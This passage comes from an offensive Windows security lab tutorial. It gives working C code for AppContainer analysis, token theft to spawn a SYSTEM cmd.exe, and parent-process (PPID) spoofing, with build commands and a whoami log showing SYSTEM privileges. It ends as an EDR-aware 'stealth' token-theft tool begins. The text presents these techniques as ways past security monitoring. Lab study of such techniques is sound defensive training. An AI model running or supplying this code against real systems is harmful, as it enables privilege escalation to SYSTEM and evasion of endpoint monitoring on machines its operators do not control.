# offensive-windows-boundaries (continued - part 18)

    if (FAILED(hr)) {
        if (hr == HRESULT_FROM_WIN32(ERROR_ALREADY_EXISTS)) {
            printf("[*] AppContainer profile already exists, deriving SID\n");
            hr = DeriveAppContainerSidFromAppContainerName(containerName,
                                                            &pAppContainerSid);
        }
        if (FAILED(hr)) {
            printf("[-] Failed to create/derive AppContainer: 0x%lX\n", hr);
            return FALSE;
        }
    }

    // Print AppContainer SID
    LPWSTR sidString;
    ConvertSidToStringSidW(pAppContainerSid, &sidString);
    wprintf(L"[+] AppContainer SID: %s\n", sidString);
    LocalFree(sidString);

    // Set up security capabilities
    SECURITY_CAPABILITIES secCaps = {0};
    secCaps.AppContainerSid = pAppContainerSid;
    secCaps.CapabilityCount = 0;  // No capabilities = maximum restriction
    secCaps.Capabilities = NULL;

    // Create process in AppContainer
    STARTUPINFOEXW siEx = {0};
    siEx.StartupInfo.cb = sizeof(siEx);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    siEx.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)malloc(attrSize);
    InitializeProcThreadAttributeList(siEx.lpAttributeList, 1, 0, &attrSize);

    UpdateProcThreadAttribute(siEx.lpAttributeList, 0,
                              PROC_THREAD_ATTRIBUTE_SECURITY_CAPABILITIES,
                              &secCaps, sizeof(secCaps), NULL, NULL);

    PROCESS_INFORMATION pi = {0};
    WCHAR cmdLine[] = L"cmd.exe /k echo Running in AppContainer";

    if (CreateProcessW(NULL, cmdLine, NULL, NULL, FALSE,
                       EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
                       NULL, NULL, &siEx.StartupInfo, &pi)) {
        printf("[+] AppContainer process created, PID: %d\n", pi.dwProcessId);
        printf("[*] Try accessing user files from that cmd.exe\n");
        printf("[*] Try: type %%USERPROFILE%%\\Desktop\\test.txt\n");
        printf("[*] Expected: Access denied\n");
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        printf("[-] CreateProcess failed: %d\n", GetLastError());
    }

    DeleteProcThreadAttributeList(siEx.lpAttributeList);
    free(siEx.lpAttributeList);
    FreeSid(pAppContainerSid);

    return TRUE;
}

void ExplainEscapeVectors() {
    printf("\n=== AppContainer Escape Vectors ===\n\n");

    printf("[1] BROKER PROCESS EXPLOITATION\n");
    printf("-------------------------------\n");
    printf("AppContainer processes communicate with broker via IPC.\n");
    printf("Broker runs at Medium IL with more access.\n");
    printf("Exploit: Find vulnerability in broker's IPC handling.\n");
    printf("Example: Chrome's Mojo IPC, Edge's RuntimeBroker\n\n");

    printf("[2] COM OBJECT ABUSE\n");
    printf("--------------------\n");
    printf("Some COM objects are accessible from AppContainer.\n");
    printf("If a COM object has excessive functionality:\n");
    printf("  - File access via IShellItem\n");
    printf("  - Registry access via specific interfaces\n");
    printf("  - Network via COM-based protocols\n\n");

    printf("[3] NAMED OBJECT NAMESPACE LEAKS\n");
    printf("--------------------------------\n");
    printf("AppContainers have their own object namespace.\n");
    printf("But some objects may be shared globally:\n");
    printf("  - Shared memory sections\n");
    printf("  - Events, mutexes with weak DACLs\n");
    printf("  - Named pipes accessible to AC\n\n");

    printf("[4] PROCESS ATTRIBUTE MANIPULATION\n");
    printf("----------------------------------\n");
    printf("PROC_THREAD_ATTRIBUTE_SECURITY_CAPABILITIES sets AC.\n");
    printf("If parent process can be influenced:\n");
    printf("  - Spawn child without AC attribute\n");
    printf("  - Inherit less-restricted token\n");
    printf("  - Exploit token assignment logic\n\n");

    printf("[5] KERNEL VULNERABILITY\n");
    printf("------------------------\n");
    printf("AppContainer is enforced by the kernel security reference monitor.\n");
    printf("Kernel exploit = bypass ALL usermode sandboxing.\n");
    printf("This is why kernel bugs are so valuable for browser exploit chains.\n");
}

int main() {
    EnumerateAppContainerProcesses();
    CreateAppContainerProcess("cmd.exe");
    ExplainEscapeVectors();

    return 0;
}
```

**Compile and Run**

```bash
cd c:\Windows_Mitigations_Lab>
cl src\appcontainer_analysis.c  /Fe:bin\appcontainer_analysis.exe advapi32.lib userenv.lib ole32.lib
.\bin\appcontainer_analysis.exe
```

### Comparison: Integrity Levels vs AppContainer

```text
┌────────────────────────────────────────────────────────────────────┐
│         Windows Sandbox Mechanisms: IL vs AppContainer             │
├────────────────────────────────────────────────────────────────────┤
│                                                                    │
│  Operation              │ Medium IL │ Low IL    │ AppContainer     │
│  ──────────────────────────────────────────────────────────────────│
│  Read user files        │ YES       │ YES       │ NO (denied)      │
│  Write user files       │ YES       │ NO        │ NO (denied)      │
│  Write system files     │ NO*       │ NO        │ NO (denied)      │
│  Access registry HKCU   │ YES       │ YES (read)│ NO (denied)      │
│  Network access         │ YES       │ YES       │ NO (no caps)     │
│  Access current dir     │ YES       │ YES       │ NO (invalid)     │
│  IPC with other procs   │ YES       │ LIMITED   │ NO (isolated)    │
│                                                                    │
│  * Requires elevation (High IL)                                    │
│                                                                    │
│  KEY DIFFERENCES:                                                  │
│  ----------------                                                  │
│  Integrity Levels:                                                 │
│    - Enforces No-Write-Up policy (lower cannot write to higher)    │
│    - Read access preserved by default                              │
│    - Processes can still communicate via IPC                       │
│    - Used for: IE Protected Mode, sandboxed downloads              │
│                                                                    │
│  AppContainer:                                                     │
│    - Default deny for all resources                                │
│    - Requires explicit capabilities for any access                 │
│    - Isolated object namespace                                     │
│    - Used for: UWP apps, Edge/Chrome renderers, Store apps         │
│                                                                    │
│  SECURITY HIERARCHY (weakest to strongest):                        │
│    Medium IL > Low IL > AppContainer (no caps) > Kernel isolation  │
│                                                                    │
└────────────────────────────────────────────────────────────────────┘
```

### Token Manipulation

```bash
cd c:\Windows_Mitigations_Lab

cl src\token_manipulation.c /Fe:bin\token_manipulation.exe advapi32.lib
tasklist | findstr cmd.exe
# use one of these pids and try both stealing and spoofing methods
.\bin\token_manipulation.exe

cl src\token_stealth.c /Fe:bin\token_stealth.exe /MT /O2 advapi32.lib
# run the following as admin:
.\token_stealth.exe
# a new cmd should be popped
whoami
#nt authority\system
whoami /groups | findstr "Label"
#Mandatory Label\System Mandatory Level Label            S-1-16-16384
whoami /priv
# PRIVILEGES INFORMATION
```

#### Stealing and Spoofing

```c
// token_manipulation.c
// Compile: cl src\token_manipulation.c /Fe:bin\token_manipulation.exe advapi32.lib

#include <windows.h>
#include <stdio.h>
#include <sddl.h>

void DumpTokenInfo(HANDLE hToken) {
    DWORD dwSize;

    // Get user SID
    GetTokenInformation(hToken, TokenUser, NULL, 0, &dwSize);
    PTOKEN_USER pUser = (PTOKEN_USER)malloc(dwSize);
    if (GetTokenInformation(hToken, TokenUser, pUser, dwSize, &dwSize)) {
        LPSTR sidStr;
        ConvertSidToStringSidA(pUser->User.Sid, &sidStr);
        printf("  User SID: %s\n", sidStr);
        LocalFree(sidStr);
    }
    free(pUser);

    // Get privileges
    GetTokenInformation(hToken, TokenPrivileges, NULL, 0, &dwSize);
    PTOKEN_PRIVILEGES pPrivs = (PTOKEN_PRIVILEGES)malloc(dwSize);
    if (GetTokenInformation(hToken, TokenPrivileges, pPrivs, dwSize, &dwSize)) {
        printf("  Privileges (%d):\n", pPrivs->PrivilegeCount);
        for (DWORD i = 0; i < pPrivs->PrivilegeCount && i < 10; i++) {
            char privName[256];
            DWORD nameSize = sizeof(privName);
            LookupPrivilegeNameA(NULL, &pPrivs->Privileges[i].Luid, privName, &nameSize);
            printf("    %s [%s]\n", privName,
                   (pPrivs->Privileges[i].Attributes & SE_PRIVILEGE_ENABLED) ? "ENABLED" : "DISABLED");
        }
        if (pPrivs->PrivilegeCount > 10) {
            printf("    ... and %d more\n", pPrivs->PrivilegeCount - 10);
        }
    }
    free(pPrivs);
}

BOOL EnablePrivilege(HANDLE hToken, LPCSTR privilege) {
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!LookupPrivilegeValueA(NULL, privilege, &luid)) {
        return FALSE;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    if (AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL)) {
        if (GetLastError() == ERROR_NOT_ALL_ASSIGNED) {
            printf("[-] Privilege %s not held by token\n", privilege);
            return FALSE;
        }
        printf("[+] Privilege %s enabled\n", privilege);
        return TRUE;
    }

    return FALSE;
}

BOOL StealTokenFromProcess(DWORD targetPID) {
    printf("\n[*] Attempting to steal token from PID %d\n", targetPID);

    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, targetPID);
    if (!hProcess) {
        printf("[-] OpenProcess failed: %d\n", GetLastError());
        printf("    (Need SeDebugPrivilege or target must be same user)\n");
        return FALSE;
    }

    HANDLE hToken = NULL;
    if (!OpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_QUERY, &hToken)) {
        printf("[-] OpenProcessToken failed: %d\n", GetLastError());
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Opened token from PID %d\n", targetPID);
    printf("[*] Target token info:\n");
    DumpTokenInfo(hToken);

    // Duplicate the token
    HANDLE hDupToken = NULL;
    if (!DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation,
                          TokenPrimary, &hDupToken)) {
        printf("[-] DuplicateTokenEx failed: %d\n", GetLastError());
        CloseHandle(hToken);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Token duplicated successfully\n");

    // Try to create process with stolen token
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {0};

    if (CreateProcessWithTokenW(hDupToken, LOGON_WITH_PROFILE, NULL,
                                 L"cmd.exe /k echo Token stolen from PID && whoami",
                                 0, NULL, NULL, &si, &pi)) {
        printf("[+] Process created with stolen token, PID: %d\n", pi.dwProcessId);
        printf("[*] Check the new cmd.exe window - it runs with target's privileges\n");
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        printf("[-] CreateProcessWithTokenW failed: %d\n", GetLastError());
        printf("    (Need SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege)\n");
    }

    CloseHandle(hDupToken);
    CloseHandle(hToken);
    CloseHandle(hProcess);
    return TRUE;
}

BOOL PPIDSpoofing(DWORD parentPID) {
    printf("\n[*] Attempting PPID spoofing with parent PID %d\n", parentPID);

    // Open parent process
    HANDLE hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, parentPID);
    if (!hParent) {
        printf("[-] OpenProcess failed: %d\n", GetLastError());
        printf("    (Need PROCESS_CREATE_PROCESS access to parent)\n");
        return FALSE;
    }

    printf("[+] Opened parent process handle\n");

    // Initialize attribute list
    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    LPPROC_THREAD_ATTRIBUTE_LIST pAttrList = (LPPROC_THREAD_ATTRIBUTE_LIST)malloc(attrSize);

    if (!InitializeProcThreadAttributeList(pAttrList, 1, 0, &attrSize)) {
        printf("[-] InitializeProcThreadAttributeList failed: %d\n", GetLastError());
        CloseHandle(hParent);
        free(pAttrList);
        return FALSE;
    }

    // Set parent process attribute
    if (!UpdateProcThreadAttribute(pAttrList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                                    &hParent, sizeof(HANDLE), NULL, NULL)) {
        printf("[-] UpdateProcThreadAttribute failed: %d\n", GetLastError());
        DeleteProcThreadAttributeList(pAttrList);
        CloseHandle(hParent);
        free(pAttrList);
        return FALSE;
    }

    printf("[+] Process attribute set to spoof parent\n");

    // Create process with spoofed PPID
    STARTUPINFOEXA siEx = {0};
    siEx.StartupInfo.cb = sizeof(siEx);
    siEx.lpAttributeList = pAttrList;

    PROCESS_INFORMATION pi = {0};
    char cmdLine[] = "cmd.exe /k echo PPID Spoofed! Check Process Explorer";

    if (CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE,
                       EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
                       NULL, NULL, &siEx.StartupInfo, &pi)) {
        printf("[+] Process created with spoofed PPID: %d\n", pi.dwProcessId);
        printf("[*] Check Process Explorer - parent should show as PID %d\n", parentPID);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        printf("[-] CreateProcess failed: %d\n", GetLastError());
    }

    DeleteProcThreadAttributeList(pAttrList);
    CloseHandle(hParent);
    free(pAttrList);
    return TRUE;
}

int main(int argc, char* argv[]) {
    // Dump current token
    HANDLE hToken;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ALL_ACCESS, &hToken);
    printf("=== Current Token ===\n");
    DumpTokenInfo(hToken);

    // Try enabling common offensive privileges
    printf("\n=== Enabling Privileges ===\n");
    EnablePrivilege(hToken, "SeDebugPrivilege");
    EnablePrivilege(hToken, "SeImpersonatePrivilege");
    EnablePrivilege(hToken, "SeAssignPrimaryTokenPrivilege");

    CloseHandle(hToken);

    // Interactive menu
    printf("\n=== Token Manipulation Techniques ===\n");
    printf("[1] Steal token from another process\n");
    printf("[2] PPID spoofing (fake parent process)\n");
    printf("[3] Exit\n");
    printf("\nSelect option: ");

    int choice;
    if (scanf("%d", &choice) != 1) {
        printf("Invalid input\n");
        return 1;
    }

    if (choice == 1) {
        printf("Enter target PID to steal token from: ");
        DWORD pid;
        if (scanf("%d", &pid) == 1) {
            StealTokenFromProcess(pid);
        }
    } else if (choice == 2) {
        printf("Enter parent PID to spoof: ");
        DWORD pid;
        if (scanf("%d", &pid) == 1) {
            PPIDSpoofing(pid);
        }
    }

    printf("\n=== Summary ===\n");
    printf("Token stealing: Requires SeDebugPrivilege or same-user access\n");
    printf("PPID spoofing: Requires PROCESS_CREATE_PROCESS on parent\n");
    printf("Both techniques bypass many security monitoring tools\n");

    return 0;
}
```

#### Token Theft from SYSTEM Process

```c
// token_stealth.c
// Compile: cl src\token_stealth.c /Fe:bin\token_stealth.exe /MT /O2 advapi32.lib
// REQUIRES: SeDebugPrivilege (run as admin)

#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <psapi.h>
#include <sddl.h>

#pragma comment(lib, "advapi32.lib")

// OPSEC and stealth structures
typedef struct _OPSEC_CTX {
    BOOL is_edr_present;
    BOOL is_monitoring_active;
    DWORD stealth_level;
    DWORD delay_factor;
} OPSEC_CTX;

typedef struct _TARGET_PROCESS {
    DWORD pid;
    WCHAR name[256];
    DWORD session_id;
    BOOL is_critical;
    BOOL is_protected;
    double cpu_usage;
} TARGET_PROCESS;
